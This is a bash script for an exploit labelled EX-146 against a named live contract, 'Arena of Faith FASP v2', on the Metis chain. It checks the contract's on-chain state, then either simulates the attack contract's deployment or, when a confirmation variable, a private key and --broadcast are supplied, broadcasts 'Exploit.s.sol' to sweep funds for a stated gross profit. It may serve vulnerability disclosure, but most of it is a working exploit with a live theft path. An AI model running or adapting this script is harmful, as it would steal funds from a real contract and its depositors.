#!/usr/bin/env bash
# EX-146 Arena of Faith FASP v2 native-METIS profit inflation (Metis chainId 1088).
# Default: read-only live-node simulation via eth_estimateGas (NO broadcast, NO key required).
# Broadcast is guarded by CONFIRM_BROADCAST=YES_BROADCAST_EX-146 + PRIVATE_KEY + --broadcast.
set -euo pipefail
cd "$(dirname "$0")"

EXPECTED_CHAIN_ID=1088
FASP=0x55Bfdeafb30B54eeEa5783189df5F74268753007
METIS_ERC20=0xDeadDeAddeAddEAddeadDEaDDEAdDeaDDeAD0000
EXPECTED_B0=4831240000000000000
EXPECTED_DEN=160
EXPECTED_PROTOCOL_FEE=20000000000000000
EXPECTED_SUBJECT_FEE=30000000000000000
VALUE_WEI=4844052500000000000
VALUE_HEX=0x4339881577d7c800
PIN_BLOCK="${PIN_BLOCK:-23593683}"
SIM_FROM="${SIM_FROM:-0xECf01D16C9E86F61417127692f190239F20b5065}"
MODE="dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; elif [[ "${1:-}" == "--dry-run" || -z "${1:-}" ]]; then MODE="dry-run"; else echo "usage: $0 [--dry-run|--broadcast]"; exit 2; fi

if [[ -z "${RPC_URL:-}" ]]; then
  if [[ "$MODE" == "dry-run" ]]; then RPC_URL="https://andromeda.metis.io/?owner=1088"; else echo "ABORT: set RPC_URL to a Metis RPC." >&2; exit 1; fi
fi
abort(){ echo "ABORT: $*" >&2; exit 1; }

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "$EXPECTED_CHAIN_ID" ]] || abort "wrong chain id $CHAIN_ID (expected $EXPECTED_CHAIN_ID)"

BAL="$(cast balance "$FASP" --rpc-url "$RPC_URL")"
DEN="$(cast call "$FASP" "denominatorOfPrice()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')"
PFEE="$(cast call "$FASP" "protocolFeePercent()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')"
SFEE="$(cast call "$FASP" "subjectFeePercent()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')"
LIST="$(cast call "$FASP" "getProfitsTokenList()(address[])" --rpc-url "$RPC_URL")"
echo "chain=$CHAIN_ID fasp=$FASP balance_wei=$BAL denominator=$DEN protocolFee=$PFEE subjectFee=$SFEE"
echo "profitsTokenList=$LIST"

[[ "$BAL" == "$EXPECTED_B0" ]] || abort "FASP native/0xDead balance != $EXPECTED_B0 wei (state changed; re-derive report)"
[[ "$DEN" == "$EXPECTED_DEN" ]] || abort "denominatorOfPrice != $EXPECTED_DEN"
[[ "$PFEE" == "$EXPECTED_PROTOCOL_FEE" ]] || abort "protocolFeePercent != 2%"
[[ "$SFEE" == "$EXPECTED_SUBJECT_FEE" ]] || abort "subjectFeePercent != 3%"
if echo "$LIST" | tr 'A-F' 'a-f' | grep -q 'deaddeaddeaddeaddeaddeaddeaddeaddead0000'; then
  abort "0xDead native METIS is in autoRealizeProfitsTokenList (bug mitigated; abort)"
fi

BYTECODE="$(forge inspect AofAtom bytecode)"
[[ "$BYTECODE" == 0x* ]] || abort "forge inspect failed"

if [[ "$MODE" == "dry-run" ]]; then
  echo "=== EX-146 DRY RUN (live-node eth_estimateGas simulation only; no tx signed/broadcast) ==="
  EST="$(cast rpc --rpc-url "$RPC_URL" --raw eth_estimateGas "[{\"from\":\"$SIM_FROM\",\"data\":\"$BYTECODE\",\"value\":\"$VALUE_HEX\"}]" 2>&1)" || abort "live eth_estimateGas failed: $EST"
  echo "constructor eth_estimateGas=$EST"
  echo "expected value_wei=$VALUE_WEI sweep_wei=9675167500000000000 gross_profit_wei=4831115000000000000"
  echo "=== EX-146 DRY RUN COMPLETE: no transaction signed or broadcast ==="
else
  [[ "${CONFIRM_BROADCAST:-}" == "YES_BROADCAST_EX-146" ]] || abort "set CONFIRM_BROADCAST=YES_BROADCAST_EX-146 to authorize broadcast"
  [[ -n "${PRIVATE_KEY:-}" ]] || abort "PRIVATE_KEY env required for broadcast (never put it in a file)"
  echo "=== EX-146 BROADCAST chain=$CHAIN_ID fasp=$FASP value_wei=$VALUE_WEI ==="
  DRY_RUN=false forge script script/Exploit.s.sol:ExploitScript --rpc-url "$RPC_URL" --broadcast -vvv
fi
